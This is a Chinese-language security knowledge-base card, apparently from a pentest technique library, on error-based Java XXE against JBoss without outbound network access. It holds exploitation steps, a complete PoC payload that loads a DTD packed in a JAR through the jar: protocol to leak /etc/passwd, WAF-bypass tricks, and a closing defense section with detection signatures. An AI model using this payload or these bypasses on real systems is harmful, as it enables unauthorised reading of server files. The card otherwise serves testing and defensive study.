---
id: web-generic-xxe-java-jar-local-dtd-error-based-file-read
title: 'Java XXE 无外网打本地 DTD：jar: 协议读取 JAR 内 DTD，重定义可注入实体并借 JBoss 报错回显读取本地文件'
type: scenario
domain: web
path: web/generic/xxe
technique: java-jar-local-dtd-error-based-xxe
tags:
- xxe
- java
- jboss
- local-dtd
- jar-protocol
- error-based
- no-egress
- file-read
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V916
  verified_at: '2026-11-17T17:53:20+08:00'
  notes: '已对照原文与 2 张图片核对：JSON→XML/省略声明、SYSTEM " file:// 前导空格绕 WAF、jar:file:///...!/schema/xmlschema/XMLSchema.dtd、重定义 %xs-datatypes 的嵌套 %file/%eval/%error 载荷均与原文一致；图 02 实测 500 回显 org.dom4j.DocumentException 且异常消息带出 /etc/passwd，图 01 为 dtd-finder 输出（含 The entity dependency is injectable）。修正异常名表述（原文截图是 org.dom4j.DocumentException，非 FileNotFoundException 字样），预期回显按截图改正。dedup_review 成立：与 web-generic-xxe-local-dtd-error-based 为同一大类但不同链——既有卡是 WebSphere 文件系统 DTD/%condition 的公开思路总结（medium 未复现），本卡是 JBoss JAR 内 DTD + jar: 协议 + dtd-finder + 实测报错回显，环境/取 DTD 方式/PoC/证据均不同，保留并列，不合并。'
url: /docs/web/generic/xxe/web-generic-xxe-java-jar-local-dtd-error-based-file-read/
draft: false
kb_aliases:
- jar 协议 XXE
- jar:file 本地 DTD
- JBoss XXE 报错回显
- dtd-finder
- 无外网 XXE 读文件
- XMLSchema.dtd xs-datatypes
- WAF 空格绕过 file 协议
---

## 一句话结论

盲 XXE 且 HTTP 外带不可用时，若目标为 Java 应用（案例 JBoss）且会把 XML 解析异常详细回显，可用 `jar:file:///...!/path/XMLSchema.dtd` 引用 JAR 包内自带的 DTD，重定义其中被引用的可注入参数实体（如 `%xs-datatypes`），把要读的文件内容嵌入一个故意触发异常的实体，文件内容会随外部实体解析异常（案例为 `org.dom4j.DocumentException`，底层为文件读取失败）出现在错误响应里。

## 原理

- **纯 JSON API 也会解析 XML**：应用所有端点看似只接收 JSON，但把请求 `Content-Type` 改成 `application/xml` 并提交 XML 后，服务端同样进入 XML 解析器；JSON 转 XML 重放即可开始测试 XXE。
- **WAF 绕过**：不写 XML 声明、直接提交 `<root>...` 可绕过只检查声明的规则；`SYSTEM " file:///etc/passwd"` 在协议前加一个空格可绕过按 `file://` 前缀匹配的 WAF（解析器允许实体值前导空白）。
- **为什么普通实体读不到文件**：应用对元素值做严格字符校验（只允许字母数字），读 `/etc/passwd` 或不存在文件时返回的是「权限不足/文件不存在」之类的详细错误而非内容，只能确认 XXE 存在与文件可访问性，不能外带内容。
- **本地 DTD 作为「远程 DTD」替身**：外部 DTD 是触发参数实体嵌套与错误外带的标准载体，但 HTTP OOB 不可用。若系统内已有 DTD 文件，且其中包含「被 DTD 自身引用的参数实体」（如 `<!ENTITY % random (%injectable;)>`），就可以在 DOCTYPE 内部子集里先重定义该实体，再引入 DTD；实体「同名只取第一次定义」的规则使 DTD 展开时使用攻击者内容。
- **jar: 协议解决「DTD 只在 JAR 里」**：Java 应用（尤其 JBoss/WildFly 模块化布局）的 DTD 往往打包在 JAR 内，文件系统上没有独立 `.dtd` 文件。Java 的 URL 处理器支持 `jar:file:///path/x.jar!/inner/path.dtd`，解析器可通过它把 JAR 内的 DTD 当外部 DTD 加载，从而获得可覆盖的参数实体。
- **错误外带闭环**：重定义内容里依次构造 `%file;`（`SYSTEM " file:///etc/passwd"`）和 `%eval;`→`%error;`（指向不存在的 `file:///abcxyz/%file;`），解析器解析错误实体时抛出异常，异常消息包含展开后的文件内容；应用把异常栈回显到 500 页面，内容即被读出。
- **如何找到可用 DTD**：用与目标同版本镜像 `docker export` 出文件系统，运行 GoSecure 的 `dtd-finder`，它会枚举 JAR/ZIP 内 DTD 并标注「The entity dependency is injectable」，再取对应 JAR 内路径构造 `jar:` URL。

## 触发条件

- 目标为 Java XML 解析器（案例 JBoss），允许 DOCTYPE、外部参数实体与外部 DTD 加载。
- 应用会将解析异常/错误栈详细回显（案例 500 页面为 `org.dom4j.DocumentException`，异常消息中直接包含 `/abcxyz/` 与文件内容）。
- 目标文件系统中存在带「可注入参数实体」的本地 DTD：独立文件或（Java 常见）JAR 包内条目，且路径可通过同版本镜像 + dtd-finder 或指纹确定。
- 无法使用 HTTP OOB（不出网/被 WAF 阻断/仅 DNS 可用），但能正常提交 XML 请求。

## 利用步骤

1. 把 JSON 请求体转换为等价 XML，`Content-Type: application/xml` 重放，确认服务端解析 XML 并返回详细错误（识别中间件为 JBoss 等）。
2. 先验证 XXE：`<!ENTITY x SYSTEM " file:///etc/passwd">` 放在元素中，通过「文件存在/权限不足」错误确认读文件能力；协议前可加空格绕过 WAF。
3. 确定本地 DTD：确认目标中间件版本，拉取同版本镜像/安装包，`docker export` 后运行 `dtd-finder`，找含可注入实体的 DTD 及其 JAR 内路径。
4. 构造 DOCTYPE：`<!ENTITY % x SYSTEM "jar:file:///<jar绝对路径>!/<dtd内部路径>">`，在内部子集中重定义目标 DTD 使用的参数实体（如 `%xs-datatypes`），其内容里嵌套 `%file`、`%eval`、`%error`，然后 `%x;`。
5. 提交 XML，从 500/解析错误响应中提取文件内容；更换 `resource=`/`file://` 路径读取其它文件。
6. 若报错被统一包装，尝试其它 DTD/实体名、其它触发点，或改用 DNS/OOB 通道。

## PoC

核心 payload（案例的 JBoss 路径与 JAR 名以目标实际版本为准）：

```xml
<!DOCTYPE root [
<!ENTITY % x SYSTEM
"jar:file:///jboss-as/modules/system/layers/base/org/jboss/security/xacml/main/jbossxacml-x.x.x.Final-redhat-x.jar!/schema/xmlschema/XMLSchema.dtd">
<!ENTITY % xs-datatypes ' <!ENTITY % file SYSTEM " file:///etc/passwd">
        <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM ' file:///abcxyz/%file;'>">
        %eval;
        %error;
'>
%x;
]>
<root>
<id>1</id>
<name>test</name>
</root>
```

请求：

```http
POST /api/... HTTP/1.1
Content-Type: application/xml

<上面的 XML>
```

预期 500 错误页中出现：

```text
org.dom4j.DocumentException: /abcxyz/root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
...
```

（文件内容随异常消息返回；案例截图中 500 页面完整回显了 `/etc/passwd`。）

## 变体与关联

- **通用本地 DTD 版**：不依赖 jar 协议、直接用文件系统 `.dtd`（如 WebSphere `sip-app_1_0.dtd`、`%condition`）见 [[web-generic-xxe-local-dtd-error-based]]；本卡补充 Java 打包场景的 `jar:` 取 DTD 与 JBoss 实测。
- **有出网时**：远程 DTD + 参数实体 OOB 见 [[web-generic-xxe-data-uri-upload-external-dtd-oob]]；有回显时直接 in-band 读文件见 [[web-generic-xxe-php-libxml-noent-inband-file-read]]。
- **DTD 发现自动化**：GoSecure `dtd-finder` 输入为容器导出的文件系统，输出 JAR 内 DTD 路径与可注入实体名；同一思路可扫 Tomcat、WebLogic、Spring 等镜像。
- **WAF 绕过**：`SYSTEM " file://` 前导空格、省略 XML 声明在多个 WAF 上有效；只按前缀正则匹配协议的防护可被此绕过。
- **边界**：目标无可用本地 DTD（含 JAR 内）、解析器禁用外部参数实体或 `jar:` 协议、异常不回显、文件内容含破坏 DTD/XML 语法的字符时失败。

## 检测与防御

- **解析器加固**：禁用 DOCTYPE、外部实体与外部参数实体（`XMLConstants.FEATURE_SECURE_PROCESSING`、禁用 `http://apache.org/xml/features/nonvalidating/load-external-dtd`、`ACCESS_EXTERNAL_DTD` 为空），从根本上阻断本地/`jar:` DTD 加载。
- **错误处理**：统一错误页，不把 XML 解析异常原文返回客户端；服务端日志脱敏。
- **检测**：请求中出现 `jar:file://`、`!/`、`XMLSchema.dtd`、`%xs-datatypes`、`&#x25;error`、`FileNotFoundException`/`DocumentException` 等特征；响应错误页出现 `/etc/passwd` 内容或异常栈；Java 进程访问 JAR 内 DTD 的异常行为；对 `Content-Type: application/xml` 的异常探测。
- **最小权限**：限制 Web 进程可读文件与 JAR 范围；升级中间件并移除不必要的示例/模块 JAR，减少可用 DTD 面。
